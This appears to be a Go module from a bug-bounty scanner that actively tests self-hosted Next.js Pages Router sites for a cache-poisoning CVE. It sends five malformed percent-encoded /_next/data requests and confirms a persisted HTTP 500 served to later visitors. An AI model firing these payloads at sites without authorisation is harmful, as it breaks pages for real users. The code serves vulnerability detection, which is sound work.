// Package pagesroutercachepoison tests for CVE-2026-94543
// (GHSA-4jqv-mc3x-m676): "Cross-Route Cache Poisoning in Pages Router"
// -- self-hosted Next.js deployments using the Pages Router with
// static generation (SSG) or Incremental Static Regeneration (ISR)
// have response cache entries "not sufficiently bound to their source
// route", letting an attacker craft a request that replaces a page's
// cache entry with content from a different route. Fixed in Next.js
// 15.5.27 / 16.3.8 (so every 15.5.x release up to and including
// 15.5.26 ships this). Applications on Vercel's managed platform are
// explicitly out of scope per the advisory.
//
// This is a SIBLING advisory to CVE-2026-94484, which
// internal/modules/nextcachepoison already covers -- but a genuinely
// different precondition. nextcachepoison only fires when a site has a
// root-level catch-all route ("/[...slug]") serving arbitrary unknown
// paths at the domain root; the overwhelming majority of real Pages
// Router sites instead use ordinary nested dynamic routes
// ("/blog/[slug]", "/products/[id]") with NO root catch-all at all, so
// nextcachepoison's own applicability gate never fires for them. This
// package fills exactly that gap, targeting the Pages-Router-specific
// "/_next/data/<buildId>/<path>.json" data-fetching endpoint (an
// endpoint the App Router doesn't even have), using the identical,
// already-validated-safe confirmation methodology nextcachepoison
// built and lab-tested: see that package's own doc comment for why a
// bare "unknown path still gets served" signal proves nothing by
// itself (reproduced on patched Next.js too), and why only a payload
// that reproduces a persisted error TWICE in a row on the exact same
// URL -- while a sibling control URL stays healthy -- is trusted as
// real evidence. Do not duplicate nextcachepoison's own root-catch-all
// logic here, and do not duplicate this package's data-endpoint logic
// there; they cover different, non-overlapping preconditions of
// sibling CVEs in the same September 2026 Next.js security release.
//
// Severity is Medium (matching the advisory's own CVSS 6.3) and a
// Finding is only ever created after the full differential,
// twice-reproduced proof below -- never from the applicability gate
// alone.
//
// Live-tested (2026-10-07) against a real, locally built and run
// Next.js 15.5.26 app (exact target version) with a genuine
// "pages/blog/[slug].js" ISR route (getStaticPaths fallback:
// 'blocking'): the applicability gate correctly confirmed (a fresh,
// never-defined slug's /_next/data/<buildId>/blog/<slug>.json came back
// 200 with real pageProps JSON). None of this package's five
// percent-encoding variants reproduced a persisted 500 against that
// real server in this minimal configuration -- the same honest
// limitation internal/modules/nextcachepoison's own doc comment already
// documents for its sibling CVE-2026-94484 ("reproducing the EXACT
// trigger payload wasn't achieved in this app's minimal lab config").
// This package is shipped anyway because (a) it can never produce a
// false positive regardless of whether the real trigger is ever found
// -- the twice-reproduced-persistence proof is the only thing that can
// create a Finding at all, and (b) real production deployments (custom
// servers, specific route-segment configs, concurrent ISR regeneration
// under load) may expose a code path this minimal lab didn't.
package pagesroutercachepoison

import (
	"context"
	"crypto/rand"
	"crypto/tls"
	"encoding/hex"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"regexp"
	"strings"
	"time"

	"bbtool/internal/httpcheck"
	"bbtool/internal/httpproxy"
	"bbtool/internal/rawreq"
)

const SeverityMedium = "medium"

// Finding is one observation from this package.
type Finding struct {
	Title       string
	Severity    string
	Description string
	Evidence    string
	URL         string
	Exploited   bool
	RawRequest  string
}

func newClient(ctx context.Context) *http.Client {
	transport := &http.Transport{TLSClientConfig: &tls.Config{InsecureSkipVerify: true}}
	httpproxy.Apply(ctx, transport)
	return &http.Client{
		Timeout:   15 * time.Second,
		Transport: transport,
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			return http.ErrUseLastResponse
		},
	}
}

func randomSegment() string {
	b := make([]byte, 8)
	_, _ = rand.Read(b)
	return "bbtool-prcp-" + hex.EncodeToString(b)
}

type response struct {
	status      int
	body        string
	contentType string
	rawReq      string
}

func fetch(ctx context.Context, client *http.Client, targetURL string) (response, error) {
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, targetURL, nil)
	if err != nil {
		return response{}, err
	}
	req.Header.Set("User-Agent", "bbtool/0.1 (authorized-scan)")
	rawReq := rawreq.Capture(req)
	resp, err := client.Do(req)
	if err != nil {
		return response{}, err
	}
	defer resp.Body.Close()
	body, err := io.ReadAll(io.LimitReader(resp.Body, 256*1024))
	if err != nil {
		return response{}, err
	}
	return response{status: resp.StatusCode, body: string(body), contentType: resp.Header.Get("Content-Type"), rawReq: rawReq}, nil
}

var buildIDRe = regexp.MustCompile(`"buildId"\s*:\s*"([^"]+)"`)

// extractBuildID pulls Next.js's own __NEXT_DATA__.buildId out of a
// Pages Router page's HTML. An App Router page has no such field at
// all (it uses React Server Components, not this JSON blob), so a
// failure here is itself a useful (if implicit) "not Pages Router"
// signal, not an error.
func extractBuildID(html string) (string, bool) {
	m := buildIDRe.FindStringSubmatch(html)
	if m == nil {
		return "", false
	}
	return m[1], true
}

// dataJSONLooksValid reports whether body is a real Pages Router
// getStaticProps/getServerSideProps JSON payload -- not just "any JSON"
// or an HTML error page a misconfigured server might return with a
// 200. Requiring both "pageProps" AND the pathname-free top-level
// shape Next.js's own data endpoint always uses keeps this from ever
// matching an unrelated JSON API a target might also expose.
func dataJSONLooksValid(status int, contentType, body string) bool {
	if status != http.StatusOK {
		return false
	}
	if !strings.Contains(strings.ToLower(contentType), "application/json") {
		return false
	}
	trimmed := strings.TrimSpace(body)
	if !strings.HasPrefix(trimmed, "{") {
		return false
	}
	return strings.Contains(body, "pageProps")
}

// dirPrefix returns the directory portion of a URL path (everything up
// to and including the final "/"), e.g. "/blog/post-1" -> "/blog/".
// Root-level paths ("/", "/post") have no usable directory prefix for
// this package's purposes (that precondition belongs to
// internal/modules/nextcachepoison instead) and return ok=false.
func dirPrefix(path string) (string, bool) {
	path = strings.TrimSuffix(path, "/")
	idx := strings.LastIndex(path, "/")
	if idx <= 0 {
		return "", false
	}
	return path[:idx+1], true
}

// encodingVariants mirrors nextcachepoison's own set of independent,
// real percent-encoding techniques known to confuse path/segment
// normalization -- reused verbatim here (not imported, to keep each
// CVE-specific package self-contained per this project's convention)
// since both advisories patch the same underlying incremental-cache
// layer in the same September 2026 release.
var encodingVariants = []struct {
	name    string
	applied func(nonce string) string
}{
	{"encoded literal slash inside the segment", func(n string) string { return n + "%2Ftail" }},
	{"double percent-encoding", func(n string) string { return "%2561%2562" + n }},
	{"encoded NUL byte", func(n string) string { return n + "%00" }},
	{"encoded zero-width/bidi-control characters", func(n string) string { return n + "%E2%80%8B%E2%80%AE" }},
	{"incomplete multi-byte percent-encoding", func(n string) string { return n + "%E2%82" }},
}

// Check actively tests pageURL (a real, already-crawled Pages Router
// page) for CVE-2026-94543. It only ever requests the page's own
// buildId-derived "/_next/data/.../*.json" endpoint under freshly
// generated random nonce segments the real application never defines
// -- a legitimate route can never be mistaken for, or disturbed by,
// this check.
func Check(ctx context.Context, pageURL string, onAttempt func(string)) []Finding {
	u, err := url.Parse(pageURL)
	if err != nil || u.Scheme == "" || u.Host == "" {
		return nil
	}
	prefix, ok := dirPrefix(u.Path)
	if !ok {
		return nil // root-level page: nextcachepoison's own precondition, not this package's
	}
	base := u.Scheme + "://" + u.Host

	client := newClient(ctx)

	if onAttempt != nil {
		onAttempt("pagesroutercachepoison: fetching " + pageURL + " to extract its Next.js buildId")
	}
	page, err := fetch(ctx, client, pageURL)
	if err != nil || page.status != http.StatusOK || httpcheck.LooksLikeBlockPage(page.body) {
		return nil
	}
	buildID, ok := extractBuildID(page.body)
	if !ok {
		return nil // not a Pages Router page (no __NEXT_DATA__.buildId) -- nothing to test
	}

	dataBase := base + "/_next/data/" + buildID + prefix

	// Step 1: cheap applicability gate. A fresh, never-defined nonce
	// slug under this page's own directory must come back as a valid
	// Pages Router data payload (200, application/json, "pageProps")
	// -- proof this route serves unknown slugs dynamically via
	// ISR/SSG fallback through the data-fetching endpoint. This alone
	// proves nothing about the vulnerability (ordinary, intentional
	// ISR fallback behavior looks identical on a patched install) --
	// it only decides whether the more expensive differential probe
	// below is worth running at all, exactly as nextcachepoison's own
	// root-catch-all gate does for its different precondition.
	gateNonce := randomSegment()
	if onAttempt != nil {
		onAttempt("pagesroutercachepoison: checking whether " + prefix + " serves unknown slugs via /_next/data (ISR fallback)")
	}
	gateRes, err := fetch(ctx, client, dataBase+gateNonce+".json")
	if err != nil || !dataJSONLooksValid(gateRes.status, gateRes.contentType, gateRes.body) {
		return nil
	}

	var out []Finding
	for _, variant := range encodingVariants {
		if ctx.Err() != nil {
			break
		}
		if f := tryVariant(ctx, client, dataBase, variant.name, variant.applied, prefix, onAttempt); f != nil {
			out = append(out, *f)
			// One fully-confirmed, twice-reproduced persisted error
			// already proves the impact; trying every remaining
			// variant on top of that adds risk (more broken cache
			// entries persisted into this real app) without adding
			// confidence.
			break
		}
	}
	return out
}

func tryVariant(ctx context.Context, client *http.Client, dataBase, name string, applied func(string) string, routePrefix string, onAttempt func(string)) *Finding {
	controlNonce := randomSegment()
	payloadNonce := randomSegment()
	payloadURL := dataBase + applied(payloadNonce) + ".json"

	if onAttempt != nil {
		onAttempt(fmt.Sprintf("pagesroutercachepoison: trying %s at %s", name, payloadURL))
	}

	control1, err := fetch(ctx, client, dataBase+controlNonce+".json")
	if err != nil || control1.status != http.StatusOK {
		return nil // can't tell a real effect from pre-existing instability
	}

	attempt1, err := fetch(ctx, client, payloadURL)
	if err != nil || attempt1.status != http.StatusInternalServerError {
		return nil // this technique had no effect against this target
	}

	// Re-check a SIBLING control path immediately: if the whole
	// data-fetching layer (or the origin) is simply down/degraded right
	// now, every request would 500, and that's not this vulnerability.
	control2, err := fetch(ctx, client, dataBase+randomSegment()+".json")
	if err != nil || control2.status != http.StatusOK {
		return nil
	}

	// THE DECISIVE STEP: re-request the EXACT SAME payload URL again.
	// A one-off crash recovers; a persisted/cached error response does
	// not -- that's the cross-route cache-key collision this advisory
	// describes, and the only thing this package ever trusts enough to
	// report.
	if onAttempt != nil {
		onAttempt("pagesroutercachepoison: re-requesting the same /_next/data URL to check the 500 persisted (cache poisoning) rather than being a one-off error")
	}
	attempt2, err := fetch(ctx, client, payloadURL)
	if err != nil || attempt2.status != http.StatusInternalServerError {
		return nil
	}

	return &Finding{
		Title:    "Next.js Pages Router Cross-Route Cache Poisoning (CVE-2026-94543)",
		Severity: SeverityMedium,
		Description: fmt.Sprintf(
			"This Next.js Pages Router application serves unknown slugs under %s through its ISR/SSG data-fetching "+
				"endpoint (confirmed via a valid pageProps JSON response for a never-seen-before slug). Requesting a "+
				"single unauthenticated, valid-but-unusual percent-encoded /_next/data URL (%s: %s) returned HTTP 500 "+
				"instead of the expected JSON payload, and requesting that EXACT SAME URL again ALSO returned HTTP 500 -- "+
				"while a sibling, plainly-encoded slug requested at the same two moments stayed healthy at HTTP 200, "+
				"ruling out a general outage. That persistence across two independent requests is the signature of "+
				"CVE-2026-94543 / GHSA-4jqv-mc3x-m676: this response-cache entry is not sufficiently bound to its "+
				"source route, so a single crafted request keeps serving a broken response to every visitor of that "+
				"exact URL until the entry is revalidated or the deployment is restarted. The advisory describes the "+
				"full impact as a page's cache entry being replaced with CONTENT FROM A DIFFERENT ROUTE (not just an "+
				"error page) -- this finding demonstrates the underlying cache-key collision is real and triggerable "+
				"here, not the specific cross-route content substitution, which needs knowledge of a second specific "+
				"route to target and was not attempted (see this package's own doc comment and "+
				"internal/modules/nextcachepoison's identical reasoning for its sibling CVE). Upgrade Next.js to "+
				">=15.5.27 (or >=16.3.8), which scopes every response-cache entry to its source route.",
			routePrefix, name, payloadURL,
		),
		Evidence: fmt.Sprintf(
			"control (plain nonce) before: HTTP %d; payload (%s) attempt 1: HTTP %d; sibling control after: HTTP %d; payload attempt 2 (same URL): HTTP %d",
			control1.status, name, attempt1.status, control2.status, attempt2.status,
		),
		URL:        payloadURL,
		Exploited:  true,
		RawRequest: attempt2.rawReq,
	}
}
